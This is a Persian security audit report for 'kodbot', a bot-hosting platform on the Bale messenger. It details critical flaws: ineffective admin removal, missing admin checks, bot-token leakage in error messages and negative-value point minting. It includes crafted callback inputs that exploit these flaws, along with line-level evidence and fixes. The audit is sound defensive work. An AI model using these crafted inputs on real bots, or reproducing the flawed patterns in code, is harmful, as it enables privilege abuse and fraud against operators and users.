# گزارش اولیهی ممیزی کدبات (نسخهی ماژولار) — AUDIT_REPORT

> این گزارش **پیش از هرگونه اصلاح** تهیه شده است. وضعیت اصلاح هر مورد پس از مرحلهی اصلاح در همین فایل و با جزئیات در `FINAL_REFACTORING_AND_AUDIT_REPORT.md` درج شده است. مبنای بررسی: نسخهی تحویلی `kodbot_modular.zip` (دستنخورده در `tmp/orig/` نگهداری میشود). شمارهی خطها مربوط به همین نسخهی اصلی است.

## ۱. خلاصهی وضعیت پروژه

| مورد | تعداد |
|---|---|
| کل فایلهای پروژه | 129 |
| فایلهای بررسیشدهی کامل (خطبهخط) | 126 |
| فایلهای کد پایتون پکیج `kodbot/` | 119 |
| فایلهای اجرایی و تنظیمات (`kodbot_poro_max.py`، `requirements.txt`، `tools/parity_check.py`) | 3 |
| فایلهای تست (`tests/`) | 3 |
| مستندات (`README.md` کامل بررسی شد؛ سه سند دیگر فقط بهعنوان زمینه) | 4 |
| فایلهای بررسینشده | ۰ فایل کد/تنظیمات — ۳ سند (`ARCHITECTURE.md`، `REFACTORING_REPORT.md`، `docs/LEGACY_MAP.md`) فقط مطالعه شدند و ممیزی کد روی آنها معنا ندارد |
| کل خطوط کد پایتون | 15,236 |

**فایلهای تولیدشده/Cache/محیط مجازی/Build:** در بستهی تحویلی وجود نداشت. **فایل استقرار مستقل** (Dockerfile، Procfile، `railway.json`، `nixpacks.toml`) هم در بسته نیست؛ اجرای Railway احتمالاً با تشخیص خودکار و دستور `python kodbot_poro_max.py` انجام میشود (به بخش ۶ مراجعه شود).

**روش ممیزی:** کد به ۸ بخش تقسیم و هر بخش توسط یک بازبین مستقل کامل خوانده شد؛ وابستگیها با نقشهی Import استخراجشده با AST، جدولهای مسیر callback/state، زمانبندها، watchdog و Media Server ردیابی شدند. یافتههای مشکوک با یک محیط آزمایشی (دیتابیس موقت، شبیهسازی Bot API بله، بدون هیچ اتصال واقعی) بهصورت پویا تأیید شدند. سپس یافتههای تکراری بین بخشها ادغام شدند (۱۴۷ یافتهی خام ← ۱۱۵ مشکل یکتا).

**خط مبنا:** همهی ۱۲۴ فایل پایتون بدون خطای Syntax؛ تستهای موجود: ۳۰ تست موفق + ۱ شکست مورد انتظار (باگ شناختهشدهی تاریخ شمسی).

| سطح | تعداد مشکل یکتا |
|---|---|
| ضروری | 20 |
| متوسط | 47 |
| عادی | 48 |
| پیشنهاد تقویتی (باگ محسوب نمیشود) | 54 (25 توصیهشده) |
| موارد مشکوک | 35 |

**خلاصهی وضعیت کلی:** ساختار ماژولار سالم است (بدون وابستگی دوری و با تستهای معماری)، اما پروژه از نظر امنیت و صحت مالی **آمادهی استقرار امن نیست**. مهمترین ریشهها:
1. **کنترل دسترسی ناقص در نقطهی اجرا:** چند شاخهی مدیریتی در جدول مسیر بدون `is_admin` اجرا میشوند و حذف مدیر عملاً بیاثر است (C-01، C-03).
2. **اجرای کد روی مفسر/سرور اصلی:** نصب pip از ایندکس یا مشخصههای دلخواه کاربر با محیط حاوی اسرار، و اجرای رباتهای کاربر بدون ایزولهسازی (C-06، C-08، C-09).
3. **یکپارچگی پرداخت و اشتراک:** عدم اعتبارسنجی pre_checkout، استفادهی چندباره از کد تخفیف یکبارمصرف، شکست فعالسازی پس از پرداخت موفق، دور ریختن پرداختهای در صف هنگام ریاستارت، اعمال نشدن انقضا و ۳۰ روزه بودن اشتراک سالانه (C-07، C-12 تا C-15، C-17).
4. **افشای اسرار و SSRF:** نمایش توکن ربات در پیام خطا، ثبت توکن در لاگ، SSRF در ابزار استخراج سایت (C-04، M-01، C-10).
5. **پایداری و منابع:** kill روی pid کهنه، حلقهی بیپایان ارسال لاگ، DoS در scraper و Media Server، نبستن اتصالها و فایلها (C-18 تا C-20، M-06، M-33، M-34).

### نقشهی بخشهای ممیزی
| بخش | محدوده | فایلها |
|---|---|---|
| G1 | اجرای رباتها، lifecycle، لاگ، بکاپ، watchdog | 13 |
| G2 | zip/staging، آپدیت، requirements/pip، دیتابیس ربات، env | 8 |
| G3 | هندلرهای آپلود/استقرار/آپدیت/دیتابیس/env | 8 |
| G4 | روتر، جدولهای مسیر، /start | 12 |
| G5 | پنل مدیریت | 15 |
| G6 | دستیار وب، scraper، خرید/پرداخت، جامعه | 17 |
| G7 | app، config، db، bale، access، media، ui، utils پایه | 31 |
| G8 | سرویسهای پرداخت/تخفیف/قرعهکشی/گزارش/همگانی، کتابخانهها، تستها، ابزارها | 22 |

## ۲. مشکلات ضروری (Critical / High Priority)

| شناسه | عنوان | فایل اصلی | دسته |
|---|---|---|---|
| C-01 | حذف مدیر دسترسی او را لغو نمی‌کند و افزودن مدیر بعدی، مدیر حذف‌شده را دوباره در دیتابیس ذخیره می‌کند | `kodbot/handlers/admin/managers.py` | امنیتی |
| C-02 | دور زدن سقف پلن با درخواست‌های استقرار pending نامحدود؛ پرشدن دیسک Volume و سیل فایل به مدیران | `kodbot/handlers/hosting/deploy.py` | امنیتی |
| C-03 | رفع مسدودی هر کاربر و بستن هر تیکت توسط کاربر عادی (شاخه‌های inline بدون is_admin) | `kodbot/handlers/routes/admin.py` | امنیتی |
| C-04 | افشای توکن ربات (BOT_TOKEN) به کاربر در پیام خطای دانلود فایل چالش | `kodbot/handlers/routes/community.py` | امنیتی |
| C-05 | ساخت امتیاز نامحدود با مقدار منفی در callback spend_lottery | `kodbot/handlers/routes/community.py` | امنیتی |
| C-06 | میرور سفارشی بدون اعتبارسنجی: نصب بسته از ایندکس دلخواه مهاجم روی مفسر اصلی کدبات (RCE/زنجیره‌ی تأمین و SSRF)، حتی بدون تأیید ادمین | `kodbot/handlers/routes/libraries.py` | امنیتی |
| C-07 | دور زدن سقف max_uses کد تخفیف (حتی کد یک‌بارمصرف/۱۰۰٪) با اعتبارسنجی در لحظه‌ی ورود و مصرف بی‌شرط در لحظه‌ی پرداخت | `kodbot/services/discounts.py` | امنیتی |
| C-08 | اجرای کد ربات کاربر بدون هیچ ایزوله‌سازی؛ دسترسی کامل به دیتابیس اصلی، اسرار و ربات‌های دیگر | `kodbot/services/hosting/process.py` | امنیتی |
| C-09 | اجرای مشخصه‌های دلخواه pip از requirements.txt با محیط کامل اسرار کدبات و بدون محدودیت منابع | `kodbot/services/hosting/requirements.py` | امنیتی |
| C-10 | SSRF در ابزار استخراج سایت: بلاک‌لیست رشته‌ای قابل دور زدن، دنبال کردن redirect و واکشی assetهای دلخواه | `kodbot/services/web_scrape.py` | امنیتی |
| C-11 | اجرای تست‌ها با دستور مستند README، دیتابیس واقعی DATA_DIR را تغییر می‌دهد و شناسه‌ی 444 را مدیر دائمی می‌کند؛ تست ایزوله‌بودن در discover شکست می‌خورد | `tests/test_services.py` | امنیتی |
| C-12 | چرخه‌ی فاکتور بدون رکورد سمت سرور: pre_checkout همه را تأیید می‌کند، pay_now فاکتورهای متعدد با یک کد تخفیف می‌سازد و پرداخت دوم بدون فعال‌سازی و بدون ثبت از دست می‌رود | `kodbot/handlers/commerce/subscription.py` | دیتابیس |
| C-13 | پرداخت موفق با کد تخفیفِ قبلاً مصرف‌شده توسط همان کاربر، به‌خاطر IntegrityError اشتراک را فعال نمی‌کند و پرداخت ثبت نمی‌شود | `kodbot/services/payments.py` | دیتابیس |
| C-14 | انقضای اشتراک (plan_expires_at) هیچ‌جا جز web_scrape اعمال نمی‌شود؛ پلن پولی برای همیشه می‌ماند | `kodbot/access/plans.py` | منطقی |
| C-15 | هنگام راه‌اندازی همه‌ی آپدیت‌های در صف، از جمله successful_payment، دور ریخته می‌شوند | `kodbot/app.py` | منطقی |
| C-16 | state ماشین FSM با /start، /menu، main_menu و دکمه‌های «انصراف» پاک نمی‌شود؛ پیام بعدی ادمین به عملیات حساس قبلی اعمال می‌شود (بازنویسی توکن پرداخت، پیام همگانی، پیام به کاربر) | `kodbot/handlers/router.py` | منطقی |
| C-17 | اشتراک سالانه (yearly) فقط ۳۰ روز اعتبار می‌گیرد — ناسازگاری کلید مدت بین PLANS و payments | `kodbot/services/payments.py` | منطقی |
| C-18 | ارسال SIGKILL به pid کهنه‌ی ذخیره‌شده در دیتابیس؛ کشتن پروسه‌ی نامرتبط (حتی خود کدبات یا ربات کاربر دیگر) | `kodbot/services/hosting/process.py` | پایداری |
| C-19 | حلقه‌ی بی‌پایان stream_logs برای ربات پرلاگ: ارسال سند هر ۵ ثانیه و رشد نامحدود حافظه | `kodbot/services/hosting/logs.py` | عملکرد |
| C-20 | DoS در scraper: دانلود بدون سقف حجم، بدون مهلت کل و تعداد asset نامحدود در thread‌های پردازش آپدیت | `kodbot/services/web_scrape.py` | عملکرد |

### C-01 — حذف مدیر دسترسی او را لغو نمی‌کند و افزودن مدیر بعدی، مدیر حذف‌شده را دوباره در دیتابیس ذخیره می‌کند

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G5-01, G7-01, G6-20
- **فایل و محل دقیق:**
  - `kodbot/handlers/admin/managers.py` — handle_admin_remove_manager (L123-L146)، handle_admin_add_manager (L101-L120)، handle_admin_make_manager (L15-L30)؛ ریشه در access/admins.py get_admin_ids/sync_admin_globals (L11-L24)
  - `kodbot/access/admins.py` — get_admin_ids (L11-L19)، sync_admin_globals (L22-L24)؛ handlers/admin/managers.py L28، L114-L117، L136-L143
  - `kodbot/access/admins.py` — get_admin_ids (L11-L19)، sync_admin_globals (L22-L24)؛ handlers/admin/managers.py handle_admin_remove_manager (L136-L143)
- **فایلهای مرتبط دیگر:** `kodbot/access/admins.py`, `kodbot/config/settings.py`, `kodbot/handlers/start.py`, `tests/test_smoke.py`
- **توضیح مشکل:** sync_admin_globals مقدار settings.ADMIN_IDS را با «پایه ∪ اضافه‌ها» بازنویسی می‌کند و get_admin_ids همان settings.ADMIN_IDS را به‌عنوان «پایه» می‌خواند. پس بعد از افزودن یک مدیر اضافه، شناسه‌ی او داخل settings.ADMIN_IDS می‌ماند. handle_admin_remove_manager او را فقط از extra_admin_ids حذف می‌کند و دوباره sync_admin_globals را صدا می‌زند؛ اما get_admin_ids او را از settings.ADMIN_IDS دوباره برمی‌گرداند و is_admin هنوز True است. بدتر این‌که handle_admin_add_manager و handle_admin_make_manager مقدار extra_admin_ids را از get_admin_ids() منهای ADMIN_IDS محیطی می‌سازند، پس با اولین افزودن مدیر بعدی، مدیر حذف‌شده دوباره در دیتابیس ذخیره می‌شود و بعد از ری‌استارت هم باقی می‌ماند. پیش‌فرض هاردکد '2063033830' هم در سه جا با os.getenv تکرار شده است.
  - _جنبهی تکمیلی (G7-01):_ get_admin_ids پایه را از settings.ADMIN_IDS می‌گیرد، اما sync_admin_globals همان settings.ADMIN_IDS را با «پایه ∪ extra_admin_ids» بازنویسی می‌کند. پس هر مدیری که یک بار extra بوده و sync شده، به‌طور دائم وارد «پایه»ی درون‌حافظه می‌شود. حذف او از extra_admin_ids هیچ اثری ندارد؛ به‌علاوه handle_admin_add_manager مقدار sorted(get_admin_ids() - env_ids) را ذخیره می‌کند، پس افزودن هر مدیر دیگری مدیر حذف‌شده را دوباره در DB می‌نویسد و حذف حتی با ری‌استارت هم برنمی‌گردد.
  - _جنبهی تکمیلی (G6-20):_ get_admin_ids پایه را از settings.ADMIN_IDS می‌گیرد، اما sync_admin_globals همان settings.ADMIN_IDS را با لیست کامل (شامل مدیران اضافه) بازنویسی می‌کند. پس از حذف یک مدیر از extra_admin_ids، sync دوباره base=settings.ADMIN_IDS (که هنوز شامل او است) را برمی‌گرداند و is_admin برای او True می‌ماند تا ری‌استارت پروسه. این روی همه‌ی بررسی‌های is_admin اثر دارد، از جمله handle_scrape_approve/handle_scrape_reject در این بخش.
- **شرایط وقوع:** مدیر اصلی یک مدیر اضافه را (مثلاً به دلیل سوءاستفاده یا لو رفتن حساب) با «➖ حذف مدیر» حذف می‌کند.
- **تأثیر احتمالی:** مدیر حذف‌شده تا ری‌استارت پروسه همه‌ی اختیارات مدیر را دارد: تغییر توکن پرداخت، تغییر پلن، هدیه‌ی امتیاز، پیام همگانی، حذف/توقف ربات‌ها، دیدن env و خروجی ZIP ربات‌ها، و افزودن دوباره‌ی خودش. با هر افزودن مدیر بعدی، دسترسی او دائمی هم می‌شود. پیام «از مدیران حذف شد» به مدیر اصلی حس امنیت کاذب می‌دهد.
- **دلیل قرار گرفتن در سطح ضروری:** لغو دسترسی مدیر عمل نمی‌کند؛ دسترسی غیرمجاز به همه‌ی عملیات حساس — دور زدن کنترل دسترسی و قابل بهره‌برداری واقعی.
- **راهکار اصلاح:** شناسه‌های پایه را جدا از لیست مؤثر نگه دارید: در config/settings.py یک BASE_ADMIN_IDS تغییرناپذیر از env بسازید (با فیلتر isdigit). get_admin_ids همیشه BASE_ADMIN_IDS ∪ extra_admin_ids (از دیتابیس) را برگرداند و هرگز از settings.ADMIN_IDS نخواند؛ sync_admin_globals فقط settings.ADMIN_IDS را برای سازگاری از روی همان مقدار پر کند. در managers.py به‌جای os.getenv(... '2063033830') از settings.BASE_ADMIN_IDS استفاده شود؛ افزودن = extras ∪ {target} و حذف = extras − {target} فقط روی خود extra_admin_ids (نه get_admin_ids). یک تست بنویسید: افزودن → حذف → is_admin False؛ حذف → افزودن دیگری → مدیر حذف‌شده برنمی‌گردد.
- **شواهد:** Harness (DATA_DIR موقت، ADMIN_IDS=111): set_state(111,'admin_add_manager')+msg '444' → is_admin(444)=True, settings.ADMIN_IDS=[111,444]. سپس admin_remove_manager+'444' → پاسخ «✅ کاربر 444 از مدیران حذف شد» ولی is_admin(444)=True، extra_admin_ids='[]'، settings.ADMIN_IDS=[111,444]؛ cb(444,'admin_panel') → editMessageText «پنل مدیریت سیستم». سپس افزودن '555' → extra_admin_ids='[444, 555]'. کد: admins.py L12 `base = set(settings.ADMIN_IDS)` و L23 `settings.ADMIN_IDS = get_admin_ids()`؛ managers.py L115 `admins = set(get_admin_ids()) | {target}`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-02 — دور زدن سقف پلن با درخواست‌های استقرار pending نامحدود؛ پرشدن دیسک Volume و سیل فایل به مدیران

- **دسته:** امنیتی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-01
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/deploy.py` — handle_deploy_new (L39-L62، check_plan_limit در L44) و handle_deploy_submit (L123-L231)
- **فایلهای مرتبط دیگر:** `kodbot/access/plans.py`, `kodbot/handlers/routes/admin.py`
- **توضیح مشکل:** سقف تعداد ربات فقط در handle_deploy_new با check_plan_limit(user_id, 'bots') بررسی می‌شود و این تابع (access/plans.py L20-L24) فقط ربات‌های status='running' را می‌شمارد. ربات‌های pending و rejected شمرده نمی‌شوند و handle_deploy_submit هیچ بررسی سقف یا تعداد درخواست باز ندارد. در نتیجه یک کاربر فعال با پلن رایگان می‌تواند چرخه‌ی «استقرار جدید ← نام ← zip ← درخواست» را بی‌نهایت تکرار کند. هر بار finalize_staged_project یک پوشه‌ی دائمی در BOTS_DIR (تا MAX_UNZIPPED_MB=100 مگابایت) و یک ردیف pending می‌سازد و zip کامل (تا ۵۰ مگابایت) برای همه‌ی ADMIN_IDS ارسال می‌شود. رد درخواست (routes/admin.py L401-L410) فقط status را rejected می‌کند و پوشه را پاک نمی‌کند؛ bot_name_exists ربات‌های rejected را نادیده می‌گیرد و allocate_bot_dir پوشه‌ی جدید با پسوند تصادفی می‌سازد، پس انباشت ادامه دارد. همچنین handle_admin_approve_deploy سقف max_bots صاحب را بررسی نمی‌کند، پس با تأیید چند درخواست pending، تعداد ربات‌های running از سقف پلن فراتر می‌رود.
- **شرایط وقوع:** هر کاربر فعال‌شده (شرط deploy_new در routes/hosting.py L124-L128) که چرخه‌ی deploy_new ← ارسال نام ← آپلود zip ← deploy_submit را دستی یا با اسکریپت تکرار کند.
- **تأثیر احتمالی:** پر شدن دیسک Volume مشترک (هر درخواست تا ~۱۰۰MB دائمی) و در نتیجه شکست نوشتن در SQLite اصلی، staging، لاگ‌ها و دیتابیس ربات‌های همه‌ی کاربران (قطع کامل سرویس)؛ اسپم مدیران با فایل‌های حجیم؛ دور زدن محدودیت پلن (max_bots) پس از تأیید.
- **دلیل قرار گرفتن در سطح ضروری:** سوءاستفاده از قابلیت پرهزینه بدون نیاز به دسترسی ویژه که به DoS/قطع کل سرویس و دور زدن محدودیت پلن می‌انجامد؛ طبق تعریف بریف (outage/DoS، دور زدن محدودیت) ضروری است.
- **راهکار اصلاح:** ۱) در access/plans.py امکان شمارش وضعیت‌های running+pending (یا سقف جداگانه‌ی MAX_PENDING_DEPLOYS_PER_USER، مثلاً ۱ تا ۲ درخواست باز) اضافه شود و هم در handle_deploy_new و هم دوباره سمت سرور در handle_deploy_submit (پیش از finalize_staged_project) اعمال شود. ۲) در مسیر رد استقرار (finish_reject_deploy پیشنهادی در G3-04) پوشه‌ی ربات با همان منطق امن delete_bot_service (داخل BOTS_DIR و غیرمشترک) پاک شود. ۳) در handle_admin_approve_deploy سقف running پلن صاحب بررسی و به مدیر هشدار داده شود. تغییر رفتار (شمارش pending در سقف) مستند شود.
- **شواهد:** access/plans.py L20-L24: SELECT COUNT(*) ... FROM deployed_bots WHERE user_id=? AND status='running'. deploy.py L44 تنها فراخوانی check_plan_limit در کل جریان؛ deploy.py L123-L231 (handle_deploy_submit) هیچ بررسی سقف/نرخ ندارد؛ routes/admin.py L405-L409 فقط UPDATE deployed_bots SET status='rejected' و پوشه دست‌نخورده می‌ماند؛ services/hosting/project.py L128 در bot_name_exists شرط status != 'rejected'؛ project.py L113-L120 allocate_bot_dir پوشه‌ی تازه می‌سازد. تحلیل ایستا؛ اجرای هارنس به‌علت پر بودن ظرفیت sandbox ممکن نشد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-03 — رفع مسدودی هر کاربر و بستن هر تیکت توسط کاربر عادی (شاخه‌های inline بدون is_admin)

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-02, G5-02, G4_routes-01, G8-02
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/admin.py` — route_callback شاخه admin_unblock_user (L186-L191) و admin_close_ticket (L244-L248)
  - `kodbot/handlers/routes/admin.py` — route_callback: weekly_stats (L143-L147)، admin_unblock_user: (L186-L192)، admin_gift_points: (L193-L196)، admin_send_user: (L197-L200)، create_discount: (L209-L217)، admin_reply_ticket: (L238-L243)، admin_close_ticket: (L244-L249)، admin_deduct_points: (L265-L268)
  - `kodbot/handlers/routes/admin.py` — route_callback شاخه weekly_stats (L143-L147)
  - `kodbot/services/reports.py` — handle_weekly_stats_send (L19-L90) + routes/admin.py route_callback (L143-L147)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/admin/finance.py`, `kodbot/handlers/admin/tickets.py`, `kodbot/handlers/admin/users.py`, `kodbot/services/reports.py`
- **توضیح مشکل:** این دو شاخه عملیات نوشتنی را مستقیم داخل جدول مسیر انجام می‌دهند و برخلاف سایر شاخه‌های admin هیچ is_admin ندارند: UPDATE users SET is_blocked=0 و UPDATE tickets SET status='closed'. شاخه‌ی unblock علاوه بر آن به target_id دلخواه پیام «حساب شما رفع مسدودی شد» می‌فرستد.
  - _جنبهی تکمیلی (G5-02):_ این شاخه‌ها پشتیبان دکمه‌های پنل مدیر در handlers/admin/users.py (L142-L144, L179-L181) و handlers/admin/tickets.py (L70-L71) و panel.py (L33) هستند، اما منطق‌شان مستقیم درون جدول مسیر نوشته شده و هیچ بررسی is_admin ندارند. روتر قبل از مسیرها فقط مسدود بودن خود فرستنده را بررسی می‌کند. پس هر کاربر عادی با ارسال callback_data دلخواه می‌تواند: هر کاربر مسدود را رفع مسدودی کند (UPDATE users SET is_blocked=0)، هر تیکتی را ببندد (UPDATE tickets SET status='closed')، و گزارش آمار هفتگی سیستم (تعداد کاربران، درآمد هفته، نام برترین‌ها) را ببیند که طبق tasks/weekly.py فقط برای مدیران است. شاخه‌های gift/deduct/send_user/create_discount/reply_ticket هم برای کاربر عادی state مدیر می‌سازند (route_state آن‌ها را با is_admin رد می‌کند، اما state کاربر خراب می‌شود و پیام راهنمای مدیر برایش ارسال می‌شود).
  - _جنبهی تکمیلی (G4_routes-01):_ شاخه‌ی weekly_stats بدون هیچ بررسی is_admin تابع services/reports.handle_weekly_stats_send(query) را صدا می‌زند و خروجی را با edit_message برای فرستنده نمایش می‌دهد. خود handle_weekly_stats_send هم هیچ بررسی دسترسی ندارد (reports.py L19 به بعد). برخلاف بقیه‌ی منوهای ادمین که هندلرشان is_admin دارد، اینجا هیچ لایه‌ای دسترسی را چک نمی‌کند.
  - _جنبهی تکمیلی (G8-02):_ شاخه‌ی data == 'weekly_stats' در routes/admin.py هیچ is_admin ندارد و handle_weekly_stats_send(query) نیز هیچ بررسی دسترسی‌ای انجام نمی‌دهد و متن کامل را برمی‌گرداند که با edit_message برای فرستنده نمایش داده می‌شود.
- **شرایط وقوع:** کاربر غیرمسدود callback با data=admin_unblock_user:<user_id> یا admin_close_ticket:<ticket_id> بسازد. کاربر مسدود خودش نمی‌تواند (router قبل از مسیر مسدودی را چک می‌کند) ولی با یک حساب دوم می‌تواند حساب مسدودش را آزاد کند.
- **تأثیر احتمالی:** دور زدن کامل مکانیزم مسدودسازی ادمین (هر حساب مسدودی با یک حساب دیگر آزاد می‌شود)، بستن تیکت‌های سایر کاربران (اختلال پشتیبانی)، و ارسال پیام جعلی به شناسه‌های دلخواه از طرف ربات.
- **دلیل قرار گرفتن در سطح ضروری:** دور زدن مجوز در عملیات مدیریتی حساس و تغییر غیرمجاز داده؛ «ضروری».
- **راهکار اصلاح:** افزودن is_admin(user_id) به هر دو شاخه (یا انتقال آن‌ها به هندلر مستقل در handlers/admin/users.py و handlers/admin/tickets.py که مثل بقیه is_admin دارند) و ترجیحاً دروازه‌ی deny-by-default برای کل دامنه‌ی admin (H01).
- **شواهد:** admin.py L186-L191: elif data.startswith("admin_unblock_user:"): target_id = int(...); with get_db() as conn: conn.execute("UPDATE users SET is_blocked=0, block_reason=NULL WHERE user_id=?", (target_id,)) ... send_message(target_id, ...). L244-L248: elif data.startswith("admin_close_ticket:"): ... conn.execute("UPDATE tickets SET status='closed' WHERE id=?", (ticket_id,)). مقایسه: شاخه‌های new_lottery/draw_lottery (L272)/do_draw (L281)/list_discounts در همین فایل and is_admin(user_id) دارند. router.handle_callback_query (L59-L67) فقط مسدودی فرستنده را چک می‌کند.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-04 — افشای توکن ربات (BOT_TOKEN) به کاربر در پیام خطای دانلود فایل چالش

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-05, G7-05
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/community.py` — route_state شاخه submit_challenge (L205-L215)
  - `kodbot/handlers/routes/community.py` — route_state شاخه‌ی submit_challenge (L205-L213)
- **فایلهای مرتبط دیگر:** `kodbot/bale/client.py`, `kodbot/config/settings.py`, `kodbot/services/hosting/staging.py`
- **توضیح مشکل:** آدرس دانلود به‌صورت https://tapi.bale.ai/file/bot{TOKEN}/... ساخته و با requests.get دریافت می‌شود و در صورت requests.RequestException، متن استثنا مستقیم برای کاربر ارسال می‌شود: send_message(chat_id, f'❌ خطا در دریافت فایل: {e}'). متن HTTPError حاصل از raise_for_status شامل «for url: <URL کامل>» و متن ConnectionError شامل «Max retries exceeded with url: /file/bot<TOKEN>/...» است؛ یعنی توکن ربات برای کاربر ارسال می‌شود. پروژه تابع امن download_bale_file (services/hosting/staging.py L83-L120) دارد که این مشکل را ندارد ولی اینجا استفاده نشده است.
  - _جنبهی تکمیلی (G7-05):_ URL دانلود فایل بله توکن ربات را در مسیر دارد (`https://tapi.bale.ai/file/bot{TOKEN}/...`). در صورت هر RequestException (timeout، ConnectionError، یا HTTPError از raise_for_status) متن استثنا که شامل URL کامل است مستقیم برای کاربر ارسال می‌شود. ریشه‌ی مشترک: ساخت URLهای حاوی توکن به‌صورت پراکنده (settings.BASE_URL، staging.py، community.py) بدون helper مشترک و بدون redaction.
- **شرایط وقوع:** هر شکست شبکه یا پاسخ 4xx/5xx از سرور فایل بله هنگام ارسال کد چالش (قطعی موقت، منقضی‌شدن file_path، فایل بزرگ، اختلال شبکه). مهاجم می‌تواند بارها تلاش کند تا خطا رخ دهد.
- **تأثیر احتمالی:** در اختیار گرفتن کامل ربات اصلی با توکن: خواندن همه‌ی آپدیت‌ها/پیام‌ها و پرداخت‌ها، ارسال پیام از طرف ربات، حذف/تغییر تنظیمات وبهوک.
- **دلیل قرار گرفتن در سطح ضروری:** افشای مستقیم secret اصلی سرویس به کاربر نامعتبر.
- **راهکار اصلاح:** شاخه submit_challenge از services/hosting/staging.download_bale_file (stream، سقف حجم، timeout، پیام خطای عمومی بدون URL) استفاده کند؛ هرگز متن استثنای requests به کاربر ارسال نشود (فقط type(e).__name__ در لاگ). مقصد ذخیره با نام امن ساخته شود (یافته‌ی G4_routes-12).
- **شواهد:** community.py L205: download_url = f"https://tapi.bale.ai/file/bot{TOKEN}/{file_path_remote}"; L207: r = requests.get(download_url, timeout=30); L208: r.raise_for_status(); L212-L213: except requests.RequestException as e: send_message(chat_id, f"❌ خطا در دریافت فایل: {e}"). requests.Response.raise_for_status پیام را به شکل '<code> Client Error: <reason> for url: <self.url>' می‌سازد. staging.py L93-L119 همان دانلود را با پیام عمومی انجام می‌دهد. اجرای پویا (patch روی requests.get برای برگرداندن HTTPError) در این نوبت به‌علت اشغال sandbox ممکن نشد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-05 — ساخت امتیاز نامحدود با مقدار منفی در callback spend_lottery

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-03, G6-13
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/community.py` — route_callback شاخه spend_lottery (L145-L147)؛ ریشه در services/points.spend_points (L25-L32) و handlers/community/challenges.handle_spend_lottery (L186-L215)
  - `kodbot/handlers/community/challenges.py` — handle_spend_lottery (L186-L225)؛ handle_join_lottery_points (L148-L183)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/community/challenges.py`, `kodbot/services/points.py`
- **توضیح مشکل:** مسیر تعداد امتیاز مصرفی را با int(parts[2]) از callback_data می‌گیرد و بدون اعتبارسنجی به handle_spend_lottery می‌دهد. spend_points با کوئری UPDATE users SET points = points - ? WHERE user_id=? AND points >= ? برای مقدار منفی همیشه true است و امتیاز را افزایش می‌دهد؛ حلقه‌ی range(منفی) هم ورودی قرعه‌کشی نمی‌سازد. handle_spend_lottery همچنین min_points قرعه‌کشی را دوباره چک نمی‌کند (فقط handle_join_lottery_points چک می‌کند) و مقدار را به گزینه‌های مجاز 1/5/10/25/50 محدود نمی‌کند.
  - _جنبهی تکمیلی (G6-13):_ بررسی min_points فقط در handle_join_lottery_points (نمایش گزینه‌ها) انجام می‌شود؛ handle_spend_lottery مستقیماً با callback 'spend_lottery:<id>:<n>' قابل فراخوانی است و min_points را بررسی نمی‌کند. همچنین وضعیت active قرعه‌کشی جدا از کسر امتیاز خوانده می‌شود (اگر بین این دو draw شود امتیاز خرج و ورودی برای قرعه‌کشی پایان‌یافته ثبت می‌شود)، کسر امتیاز و INSERTها در دو اتصال/تراکنش جدا هستند و `except Exception: break` هر خطای درج را بی‌صدا می‌بلعد بدون بازگرداندن امتیاز (کامنت درباره‌ی unique constraint هم نادرست است؛ چنین constraintی وجود ندارد). n نیز به گزینه‌های مجاز [1,5,10,25,50] محدود نمی‌شود. (مقدار منفی n قبلاً به‌عنوان یافته‌ی شناخته‌شده گزارش شده.)
- **شرایط وقوع:** حداقل یک قرعه‌کشی با status='active' وجود داشته باشد؛ کاربر callback با data=spend_lottery:<lottery_id>:-1000000 بفرستد.
- **تأثیر احتمالی:** افزایش دلخواه امتیاز؛ امتیاز در فروشگاه آیتم (buy_item)، دریافت کد تخفیف ۱۰٪ نامحدود (redeem_points_discount)، رتبه‌بندی و جوایز هفتگی (announce_weekly_winners) مصرف می‌شود — دور زدن کامل اقتصاد امتیاز و زیان مالی غیرمستقیم.
- **دلیل قرار گرفتن در سطح ضروری:** دستکاری مستقیم موجودی/اعتبار کاربر با ورودی مهاجم؛ آسیب‌پذیری قابل بهره‌برداری واقعی.
- **راهکار اصلاح:** ریشه: (۱) services/points.spend_points (و add_points در مسیرهای کاربر) مقدار amount<=0 را رد کند؛ (۲) در مسیر community، parts[2] فقط اگر عدد صحیح مثبت و عضو مجموعه‌ی گزینه‌های مجاز باشد پذیرفته شود؛ (۳) handle_spend_lottery قبل از کسر، min_points و وجود قرعه‌کشی فعال را بررسی کند. ثابت گزینه‌ها در یک جا (challenges.py) تعریف و در هر دو نقطه استفاده شود.
- **شواهد:** community.py L145-L147: elif data.startswith("spend_lottery:"): parts = data.split(":"); handle_spend_lottery(query, int(parts[1]), int(parts[2])). points.py L25-L32: cur = conn.execute("UPDATE users SET points = points - ? WHERE user_id=? AND points >= ?", (amount, user_id, amount)) -> با amount=-N: points = points + N و شرط points >= -N همیشه برقرار. challenges.py L199: if not spend_points(user_id, points_to_spend): ... L206: for _ in range(points_to_spend). (int('-5') در پایتون مجاز است.) آزمون پویا در این نوبت به‌علت اشغال sandbox اجرا نشد؛ رفتار SQL قطعی است.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

